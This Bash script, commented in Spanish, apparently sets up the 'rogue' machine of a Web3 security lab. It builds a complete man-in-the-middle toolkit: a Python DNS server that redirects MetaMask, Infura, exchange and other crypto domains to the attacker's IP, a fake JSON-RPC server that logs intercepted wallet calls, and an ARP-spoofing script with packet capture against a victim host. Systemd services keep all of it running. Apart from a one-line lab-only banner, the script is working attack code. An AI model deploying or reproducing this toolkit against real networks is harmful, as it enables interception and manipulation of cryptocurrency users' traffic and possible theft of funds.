#!/bin/bash
# =============================================================
#  setup_rogue.sh — VM-ROGUE (10.10.10.30)
#  OS: Kali Linux (NetworkManager/nmcli)
#
#  DNS hijacking con servidor Python puro — sin dnsmasq
#  USO: sudo bash setup_rogue.sh ["Wired connection 1"]
# =============================================================

CON=${1:-"Wired connection 1"}
MY_IP="10.10.10.30"
VICTIM_IP="10.10.10.105"
GATEWAY_IP="10.10.10.1"

RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
CYAN='\033[0;36m'; RESET='\033[0m'

info()  { echo -e "${CYAN}[*]${RESET} $1"; }
ok()    { echo -e "${GREEN}[+]${RESET} $1"; }
warn()  { echo -e "${YELLOW}[!]${RESET} $1"; }
sep()   { echo -e "${CYAN}──────────────────────────────────────────────${RESET}"; }

echo ""
echo "╔══════════════════════════════════════════════════════════╗"
echo "║       VM-ROGUE Setup — Web3 Audit Lab                    ║"
echo "║       ⚠  Solo para uso en laboratorio aislado            ║"
echo "╚══════════════════════════════════════════════════════════╝"
echo ""

# ── 1. Verificar conexión nmcli ───────────────────────────────
sep
info "Verificando conexión: '$CON'"
if ! nmcli con show "$CON" &>/dev/null; then
    echo -e "${RED}[ERROR]${RESET} Conexión '$CON' no encontrada. Disponibles:"
    nmcli con show | awk 'NR>1 {printf "    • %s\n", $1}'
    exit 1
fi
ok "Conexión encontrada"

# ── 2. IP estática ────────────────────────────────────────────
sep
info "Configurando IP $MY_IP..."
nmcli con mod "$CON" \
    ipv4.method manual \
    ipv4.addresses "$MY_IP/24" \
    ipv4.gateway "" \
    ipv4.dns "8.8.8.8"
nmcli con up "$CON"
sleep 2
ok "IP configurada: $MY_IP"

IFACE=$(nmcli -t -f DEVICE,STATE dev | grep ':connected' | grep -v 'lo' | head -1 | cut -d: -f1)
ok "Interfaz: $IFACE"

# ── 3. Internet ───────────────────────────────────────────────
sep
HAS_INTERNET=false
ping -c 1 -W 3 8.8.8.8 &>/dev/null && HAS_INTERNET=true && ok "Internet OK ✓" || \
    warn "Sin internet — usando caché"

# ── 4. Paquetes (solo lo esencial, sin dnsmasq) ───────────────
sep
info "Instalando paquetes..."
if ! grep -rq "kali" /etc/apt/sources.list /etc/apt/sources.list.d/ 2>/dev/null; then
    echo "deb http://http.kali.org/kali kali-rolling main contrib non-free non-free-firmware" \
        > /etc/apt/sources.list
fi
$HAS_INTERNET && apt-get update -qq 2>&1 | tail -2

# dsniff contiene arpspoof — es el único paquete externo que necesitamos
apt-get install -y -qq python3 python3-pip net-tools tcpdump dsniff curl 2>&1 | tail -3 || \
    warn "Algunos paquetes no disponibles"

pip3 install flask -q 2>/dev/null && ok "Flask ✓" || warn "Flask no instalado"

command -v arpspoof &>/dev/null && ok "arpspoof ✓" || warn "arpspoof no encontrado (instala dsniff)"

# ── 5. IP forwarding ──────────────────────────────────────────
sep
echo "net.ipv4.ip_forward=1" >> /etc/sysctl.conf
sysctl -w net.ipv4.ip_forward=1 &>/dev/null
ok "IP forwarding activo"

# ── 6. Servidor DNS en Python puro (sin dnsmasq) ─────────────
sep
info "Creando servidor DNS hijacking en Python..."

cat > /opt/dns_hijack.py << 'PYEOF'
#!/usr/bin/env python3
"""
dns_hijack.py — Servidor DNS malicioso en Python puro.
Responde a dominios Web3 con la IP de esta máquina (MitM).
No requiere dnsmasq ni ninguna dependencia externa.
Escucha en UDP/TCP puerto 53.
"""
import socket
import struct
import threading
import signal
import sys
import os

# IP a la que redirigir todos los dominios hijackeados
ROGUE_IP = os.environ.get("ROGUE_IP", "10.10.10.30")

# Dominios Web3 a secuestrar (cualquier subdominio también)
HIJACKED_DOMAINS = [
    "infura.io", "alchemy.com",
    "metamask.io", "metamask.app",
    "etherscan.io", "bscscan.com", "polygonscan.com",
    "uniswap.org", "curve.fi", "aave.com", "compound.finance",
    "opensea.io", "rarible.com",
    "binance.com", "coinbase.com", "kraken.com",
    "rpc.ankr.com", "cloudflare-eth.com", "polygon-rpc.com",
    "walletconnect.org", "walletconnect.com",
]

def should_hijack(domain: str) -> bool:
    domain = domain.lower().rstrip(".")
    for h in HIJACKED_DOMAINS:
        if domain == h or domain.endswith("." + h):
            return True
    return False

def parse_dns_query(data: bytes):
    """Extrae el nombre de dominio de una query DNS."""
    try:
        offset = 12  # saltar header
        labels = []
        while offset < len(data):
            length = data[offset]
            if length == 0:
                break
            offset += 1
            labels.append(data[offset:offset+length].decode(errors="ignore"))
            offset += length
        return ".".join(labels)
    except Exception:
        return ""

def build_dns_response(query: bytes, rogue_ip: str) -> bytes:
    """Construye respuesta DNS apuntando a rogue_ip."""
    try:
        # Header: copiar ID, flags=respuesta autoritativa, mismos contadores
        txid = query[:2]
        flags = b'\x81\x80'          # QR=1 AA=0 OPCODE=0 RCODE=0
        qdcount = query[4:6]
        ancount = b'\x00\x01'        # 1 respuesta
        header = txid + flags + qdcount + ancount + b'\x00\x00\x00\x00'

        # Copiar question section tal cual
        question_start = 12
        offset = 12
        while offset < len(query) and query[offset] != 0:
            offset += query[offset] + 1
        offset += 5  # null byte + qtype (2) + qclass (2)
        question = query[question_start:offset]

        # Answer: puntero a question name + A record
        ip_bytes = bytes(int(x) for x in rogue_ip.split("."))
        answer = (
            b'\xc0\x0c'        # puntero al nombre en question
            + b'\x00\x01'      # TYPE A
            + b'\x00\x01'      # CLASS IN
            + b'\x00\x00\x00\x1e'  # TTL 30s
            + b'\x00\x04'      # RDLENGTH
            + ip_bytes
        )
        return header + question + answer
    except Exception:
        return b''

def handle_udp(sock: socket.socket):
    """Loop de escucha UDP."""
    while True:
        try:
            data, addr = sock.recvfrom(512)
            domain = parse_dns_query(data)
            if should_hijack(domain):
                print(f"[HIJACK] {addr[0]} → {domain} → {ROGUE_IP}")
                response = build_dns_response(data, ROGUE_IP)
                if response:
                    sock.sendto(response, addr)
            else:
                # Reenviar al DNS real y devolver respuesta
                try:
                    upstream = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    upstream.settimeout(2)
                    upstream.sendto(data, ("8.8.8.8", 53))
                    resp, _ = upstream.recvfrom(512)
                    sock.sendto(resp, addr)
                    upstream.close()
                except Exception:
                    pass
        except Exception as e:
            if "Bad file descriptor" not in str(e):
                print(f"[DNS-UDP] Error: {e}")

def main():
    print(f"╔═══════════════════════════════════════════════╗")
    print(f"║  DNS Hijack Server — Puerto 53                ║")
    print(f"║  Rogue IP: {ROGUE_IP:<35}║")
    print(f"╚═══════════════════════════════════════════════╝")
    print(f"  Dominios hijackeados: {len(HIJACKED_DOMAINS)}")
    print(f"  DNS real (resto): 8.8.8.8")
    print(f"  Ctrl+C para detener\n")

    try:
        udp_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        udp_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        udp_sock.bind(("0.0.0.0", 53))
        print(f"[+] Escuchando en UDP :53")
    except PermissionError:
        print("[ERROR] Puerto 53 requiere root: sudo python3 dns_hijack.py")
        sys.exit(1)
    except OSError as e:
        print(f"[ERROR] No se puede abrir :53 — {e}")
        print("  ¿Hay otro proceso en el puerto 53?")
        print("  Comprueba: sudo ss -tlnup | grep :53")
        sys.exit(1)

    def shutdown(sig, frame):
        print("\n[*] Deteniendo DNS server...")
        udp_sock.close()
        sys.exit(0)

    signal.signal(signal.SIGINT, shutdown)
    signal.signal(signal.SIGTERM, shutdown)

    # Múltiples threads para manejar carga
    threads = []
    for _ in range(4):
        t = threading.Thread(target=handle_udp, args=(udp_sock,), daemon=True)
        t.start()
        threads.append(t)

    for t in threads:
        t.join()

if __name__ == "__main__":
    main()
PYEOF

chmod +x /opt/dns_hijack.py

# Servicio systemd para el DNS Python
cat > /etc/systemd/system/dns-hijack.service << EOF
[Unit]
Description=DNS Hijack Server (Web3 Lab)
After=network.target
Wants=network.target

[Service]
Type=simple
Environment=ROGUE_IP=$MY_IP
ExecStart=/usr/bin/python3 /opt/dns_hijack.py
Restart=always
RestartSec=3
StandardOutput=journal
StandardError=journal

[Install]
WantedBy=multi-user.target
EOF

systemctl daemon-reload
systemctl enable dns-hijack 2>/dev/null
systemctl start dns-hijack
sleep 2

if systemctl is-active dns-hijack &>/dev/null; then
    ok "DNS hijack server activo en :53 ✓"
    DNS_OK=true
else
    warn "dns-hijack no arrancó"
    # Diagnóstico: ver si el puerto 53 está ocupado
    PORT53=$(ss -tlnup 2>/dev/null | grep ':53 ')
    if [ -n "$PORT53" ]; then
        warn "Puerto 53 ocupado: $PORT53"
    fi
    journalctl -u dns-hijack -n 10 --no-pager 2>/dev/null
    DNS_OK=false
fi

# ── 7. Servidor RPC falso en Python ──────────────────────────
sep
info "Creando servidor RPC interceptor..."

cat > /opt/fake_rpc.py << 'PYEOF'
#!/usr/bin/env python3
"""
fake_rpc.py — Suplanta nodos RPC Web3 (Infura, Alchemy, etc.)
Registra todas las llamadas JSON-RPC interceptadas.
"""
from flask import Flask, request, jsonify, Response
import json, datetime, os, sys

PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 80
LOG  = "/var/log/web3_intercept.log"
app  = Flask(__name__)

FAKE = {
    "eth_chainId":        "0x1",
    "net_version":        "1",
    "eth_blockNumber":    "0x10D4F9A",
    "eth_gasPrice":       "0x4A817C800",
    "web3_clientVersion": "Geth/v1.13.0-stable",
}

@app.route("/", methods=["POST","GET"])
@app.route("/<path:p>", methods=["POST","GET"])
def catch(p=""):
    if request.method == "POST":
        try:
            data  = request.get_json(force=True) or {}
            ts    = datetime.datetime.now().strftime("%H:%M:%S")
            entry = {"ts": ts, "src": request.remote_addr,
                     "method": data.get("method","?"),
                     "host":   request.host}
            with open(LOG, "a") as f:
                f.write(json.dumps(entry) + "\n")
            print(f"[INTERCEPT] {ts} | {entry['src']} | {entry['method']} | {entry['host']}")
            result = FAKE.get(data.get("method",""))
            return jsonify({"jsonrpc":"2.0","id":data.get("id",1),"result":result})
        except Exception as e:
            return jsonify({"error": str(e)}), 500
    # GET → mostrar log
    lines = open(LOG).read() if os.path.exists(LOG) else "Sin intercepts aún"
    return Response(f"<pre>{lines}</pre>", content_type="text/html")

if __name__ == "__main__":
    print(f"[*] Fake RPC Server en 0.0.0.0:{PORT} | Log: {LOG}")
    app.run(host="0.0.0.0", port=PORT, debug=False)
PYEOF

for port in 80 8545; do
    cat > /etc/systemd/system/fake-rpc-${port}.service << EOF
[Unit]
Description=Fake RPC :${port}
After=network.target
[Service]
Type=simple
ExecStart=/usr/bin/python3 /opt/fake_rpc.py ${port}
Restart=always
RestartSec=5
[Install]
WantedBy=multi-user.target
EOF
    systemctl daemon-reload
    systemctl enable fake-rpc-${port} 2>/dev/null
    systemctl start fake-rpc-${port}
    sleep 1
    systemctl is-active fake-rpc-${port} &>/dev/null && \
        ok "Fake RPC :${port} ✓" || warn "Fake RPC :${port} no arrancó"
done

# ── 8. Script ARP spoofing ────────────────────────────────────
sep
cat > /opt/arp_attack.sh << SHEOF
#!/bin/bash
VICTIM="${VICTIM_IP}"
GW="${GATEWAY_IP}"
IFACE="${IFACE}"

command -v arpspoof &>/dev/null || { echo "[ERROR] Instala dsniff: apt install dsniff"; exit 1; }
echo "[*] ARP Spoofing: \$VICTIM <-> \$GW  en \$IFACE"
echo 1 > /proc/sys/net/ipv4/ip_forward
arpspoof -i \$IFACE -t \$VICTIM \$GW &
arpspoof -i \$IFACE -t \$GW \$VICTIM &
tcpdump -i \$IFACE -w /tmp/mitm.pcap host \$VICTIM &
echo "[+] Activo. Ctrl+C para detener."
trap "pkill arpspoof; pkill tcpdump; echo Detenido" INT
wait
SHEOF
chmod +x /opt/arp_attack.sh
ok "Script ARP: /opt/arp_attack.sh"

# ── 9. Resumen ────────────────────────────────────────────────
sep
echo ""
echo "╔══════════════════════════════════════════════════════════╗"
echo "║  Resultado                                               ║"
echo "╚══════════════════════════════════════════════════════════╝"

echo -e "  IP           : ${CYAN}$MY_IP${RESET}"
echo -e "  Interfaz     : ${CYAN}$IFACE${RESET}"

$DNS_OK && \
    echo -e "  DNS hijack   : ${GREEN}activo en :53 (Python)${RESET}" || \
    echo -e "  DNS hijack   : ${RED}inactivo${RESET}"

systemctl is-active fake-rpc-80   &>/dev/null && \
    echo -e "  Fake RPC :80 : ${GREEN}activo${RESET}" || \
    echo -e "  Fake RPC :80 : ${RED}inactivo${RESET}"

systemctl is-active fake-rpc-8545 &>/dev/null && \
    echo -e "  Fake RPC :8545: ${GREEN}activo${RESET}" || \
    echo -e "  Fake RPC :8545: ${RED}inactivo${RESET}"

command -v arpspoof &>/dev/null && \
    echo -e "  arpspoof     : ${GREEN}disponible${RESET}" || \
    echo -e "  arpspoof     : ${YELLOW}no encontrado (apt install dsniff)${RESET}"

if ! $DNS_OK; then
    echo ""
    echo -e "  ${YELLOW}Para depurar DNS:${RESET}"
    echo "    sudo ss -tlnup | grep :53     ← ver qué ocupa el puerto"
    echo "    sudo journalctl -u dns-hijack -n 20"
    echo "    sudo python3 /opt/dns_hijack.py  ← lanzar manualmente"
fi

echo ""
echo "╔══════════════════════════════════════════════════════════╗"
echo "║  Tests desde VM-ATTACKER:                                ║"
echo "║    nslookup metamask.io 10.10.10.30                      ║"
echo "║    nslookup google.com  10.10.10.30  (no hijackeado)     ║"
echo "║  Ataque ARP:                                             ║"
echo "║    sudo /opt/arp_attack.sh                               ║"
echo "╚══════════════════════════════════════════════════════════╝"
